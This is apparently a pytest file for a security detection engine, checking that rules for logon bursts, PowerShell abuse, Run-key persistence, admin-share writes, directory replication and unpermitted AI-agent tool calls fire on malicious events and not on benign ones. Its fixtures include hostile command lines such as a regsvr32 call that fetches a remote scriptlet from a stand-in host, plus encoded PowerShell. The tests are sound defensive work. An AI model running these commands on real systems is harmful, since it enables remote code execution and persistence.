import uuid
from datetime import UTC, datetime, timedelta

import pytest

from app.core.config import settings
from app.detection.engine import detect
from app.detection.rules import Rule, load_rules
from app.ingestion.ingest import to_row
from app.ingestion.scenarios import open_scenario
from app.models import SecurityEvent

START = datetime(2026, 1, 1, tzinfo=UTC)
RULES = {rule.id: rule for rule in load_rules()}


def event(seconds: float = 0, fields: dict | None = None, **columns) -> SecurityEvent:
    defaults = {"track": "host", "source_type": "sysmon", "host": "pc1", "actor": "ann"}
    return SecurityEvent(
        event_id=uuid.uuid4(),
        timestamp=START + timedelta(seconds=seconds),
        source_fields=fields or {},
        **defaults | columns,
    )


def process(image: str, command: str = "", parent: str = r"C:\Windows\explorer.exe"):
    fields = {"Image": image, "CommandLine": command, "ParentImage": parent}
    return event(action="process_create", resource=image, fields=fields)


def connection(image: str, initiated: str = "true"):
    return event(action="network_connect", fields={"Image": image, "Initiated": initiated})


def powershell(message: str):
    return event(source_type="win_powershell", action="command_invoke", fields={"Message": message})


def registry(resource: str, details: str = "x"):
    return event(action="registry_value_set", resource=resource, fields={"Details": details})


def share(name: str, file: str = "", mask: str = "0x1", actor: str = "ann"):
    return event(
        source_type="win_security",
        action="share_file_access" if file else "share_access",
        actor=actor,
        fields={"ShareName": name, "RelativeTargetName": file, "AccessMask": mask},
    )


def replication(actor: str, guid: str = "1131f6ad-9c07-11d1-f79f-00c04fc2dcd2"):
    return event(
        source_type="win_security",
        action="object_operation",
        actor=actor,
        fields={"Properties": f"%%7688 {{{guid}}}"},
    )


def logons(outcomes: str, seconds_apart: float = 1, app: bool = False) -> list[SecurityEvent]:
    """'ffs' is two failed logons and then a successful one."""
    kind = {"track": "app_ai", "source_type": "app_auth", "action": "login"}
    if not app:
        kind = {"source_type": "win_security", "action": "logon"}
    names = {"f": "failure", "s": "success"}
    return [
        event(number * seconds_apart, outcome=names[letter], source_ip="10.0.0.9", **kind)
        for number, letter in enumerate(outcomes)
    ]


def api(path: str, actor: str = "ann", status: int = 200):
    return event(
        track="app_ai",
        source_type="api_gateway",
        actor=actor,
        resource=path,
        fields={"status": status},
    )


def database(table: str, bytes_out: int = 100, seconds: float = 0):
    return event(
        seconds,
        track="app_ai",
        source_type="db_audit",
        session_id="s1",
        resource=f"orders.{table}",
        fields={"bytes_out": bytes_out},
    )


def tool(name: str, agent: str = "ext-support-agent"):
    return event(
        track="app_ai", source_type="mcp_tool_call", actor=agent, resource=name, action="tool_call"
    )


SYSTEM = "C:\\Windows\\System32\\"
RUN_KEY = r"HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run\Updater"

# Rule: (events that must trigger it, similar harmless events that must not)
CASES = {
    "win-failed-logons": (logons("fffff"), logons("ffff")),
    "win-logon-after-failures": (logons("fffffs"), logons("ffs")),
    "win-process-from-wmi": (
        [process(r"C:\x.exe", parent=SYSTEM + r"wbem\WmiPrvSE.exe")],
        [process(r"C:\x.exe", parent=SYSTEM + "services.exe")],
    ),
    "win-script-host-remote-content": (
        [process(SYSTEM + "regsvr32.exe", "regsvr32 /s /u /i:http://a.example/x.sct scrobj.dll")],
        [process(SYSTEM + "regsvr32.exe", "regsvr32 /s shell32.dll")],
    ),
    "win-powershell-hidden-or-encoded": (
        [
            process(SYSTEM + "powershell.exe", "powershell -enc QQBC"),
            process(SYSTEM + "powershell.exe", "powershell -noP -w 1 -c dir"),
        ],
        [process(SYSTEM + "powershell.exe", "powershell -ExecutionPolicy Bypass -File a.ps1")],
    ),
    "win-powershell-runs-downloaded-code": (
        [powershell("CommandInvocation(Invoke-Expression)")],
        [powershell("CommandInvocation(Get-ChildItem): complex")],
    ),
    "win-powershell-network": (
        [connection(SYSTEM + r"WindowsPowerShell\v1.0\powershell.exe")],
        [connection(SYSTEM + "svchost.exe"), connection(SYSTEM + "powershell.exe", "false")],
    ),
    "win-user-folder-program-network": (
        [connection(r"C:\Users\ann\Desktop\tool.exe")],
        [
            connection(r"C:\Program Files\App\app.exe"),
            connection(r"C:\Users\ann\AppData\Local\Microsoft\OneDrive\OneDrive.exe"),
        ],
    ),
    "win-program-written-to-shared-folder": (
        [event(action="file_create", resource=r"C:\ProgramData\tool.exe")],
        [event(action="file_create", resource=r"C:\ProgramData\settings.json")],
    ),
    "win-admin-share-access": (
        [share(r"\\*\C$"), share(r"\\*\ADMIN$")],
        [share(r"\\*\IPC$"), share(r"\\*\C$", actor="pc2$"), share(r"\\*\Public")],
    ),
    "win-admin-share-program-write": (
        [share(r"\\*\C$", r"ProgramData\tool.exe", "0x17019f")],
        [share(r"\\*\C$", r"ProgramData\tool.exe", "0x1"), share(r"\\*\C$", "a.txt", "0x2")],
    ),
    "win-autostart-registry": (
        [registry(RUN_KEY)],
        [registry(r"HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer\Shell")],
    ),
    "win-powershell-autostart-registry": (
        [powershell(f"Set-ItemProperty\nvalue={RUN_KEY}")],
        [powershell(r"Set-ItemProperty HKCU:\Software\App"), powershell(f"Get-Item {RUN_KEY}")],
    ),
    "win-encoded-data-in-registry": (
        [registry(r"HKLM\SOFTWARE\x", "QQBC" * 60 + "QQ==")],
        [registry(r"HKLM\SOFTWARE\x", "Binary Data"), registry(r"HKLM\x", "QQBC")],
    ),
    "win-directory-replication": (
        [replication("ann")],
        [replication("dc1$"), replication("ann", "00000000-0000-0000-0000-000000000000")],
    ),
    "app-failed-logins": (logons("fffff", app=True), logons("ffff", app=True)),
    "app-login-after-failures": (logons("fffffs", app=True), logons("ffs", app=True)),
    "api-admin-path": (
        [api("/api/admin/users")],
        [api("/api/admin/users", "admin"), api("/api/administrators")],
    ),
    "api-access-denied": ([api("/api/orders", status=403)], [api("/api/orders")]),
    "db-sensitive-table": ([database("payroll")], [database("products")]),
    "db-large-transfer": ([database("orders", 3_000_000) for _ in range(2)], [database("orders")]),
    "mcp-tool-not-permitted": (
        [tool("disable_account"), tool("get_ticket", "unknown-agent")],
        [tool("get_ticket")],
    ),
}


def test_every_rule_has_a_case():
    assert CASES.keys() == RULES.keys()


@pytest.mark.parametrize("rule_id", CASES)
def test_rule_fires_only_on_its_positive_events(rule_id):
    positive, benign = CASES[rule_id]
    found = {i for d in detect(positive, [RULES[rule_id]]) for i in d.event_ids}
    assert found == {item.event_id for item in positive}
    assert detect(benign, [RULES[rule_id]]) == []


def test_wmi_rule_reads_the_security_log_format_too():
    fields = {"NewProcessName": r"C:\x.exe", "ParentProcessName": SYSTEM + r"wbem\WmiPrvSE.exe"}
    item = event(source_type="win_security", action="process_create", fields=fields)
    assert detect([item], [RULES["win-process-from-wmi"]])


def test_failures_outside_the_window_do_not_count():
    # With 200 seconds between them, five failures never fit in ten minutes.
    assert detect(logons("fffff", 200), [RULES["win-failed-logons"]]) == []
    assert detect(logons("fffffs", 200), [RULES["win-logon-after-failures"]]) == []


def test_one_long_burst_is_one_detection():
    detections = detect(logons("f" * 40, 60), [RULES["win-failed-logons"]])
    assert [len(detection.event_ids) for detection in detections] == [40]


def test_separate_bursts_are_separate_detections():
    second = logons("fffff")
    for item in second:
        item.timestamp += timedelta(hours=1)
    detections = detect(logons("fffff") + second, [RULES["win-failed-logons"]])
    assert [len(detection.event_ids) for detection in detections] == [5, 5]


def test_failures_of_different_accounts_are_not_added_up():
    other = logons("ffff")
    for item in other:
        item.actor = "bob"
    assert detect(logons("ffff") + other, [RULES["win-failed-logons"]]) == []


def test_result_does_not_depend_on_input_order():
    events = logons("fffffs") + [registry(RUN_KEY), replication("ann")]
    assert detect(events, list(RULES.values())) == detect(events[::-1], list(RULES.values()))


def test_rules_never_cross_tracks():
    wrong_track = event(track="app_ai", action="registry_value_set", resource=RUN_KEY)
    assert detect([wrong_track], [RULES["win-autostart-registry"]]) == []


def test_missing_fields_do_not_match_or_crash():
    empty = event(actor=None, host=None, source_type="win_security")
    assert detect([empty], list(RULES.values())) == []


def test_negative_sizes_cannot_hide_a_transfer():
    events = [database("orders", -6_000_000), database("orders", 6_000_000, seconds=1)]
    assert detect(events, [RULES["db-large-transfer"]])


@pytest.mark.parametrize("name", ["LOGIN", "DB", "MCP"])
def test_synthetic_scenarios(name):
    def found(scenario_id: str) -> list:
        records = open_scenario(scenario_id, settings.datasets_dir)
        rows = [to_row(record, raw_ref, scenario_id) for record, raw_ref in records]
        return detect([SecurityEvent(**row) for row in rows], list(RULES.values()))

    assert found(f"SYN-{name}-BENIGN") == []
    assert found(f"SYN-{name}-MALICIOUS")


def test_a_threshold_can_be_changed_without_code():
    strict = RULES["win-failed-logons"].model_dump(exclude_unset=True) | {"at_least": 2}
    assert detect(logons("ff"), [Rule.model_validate(strict)])
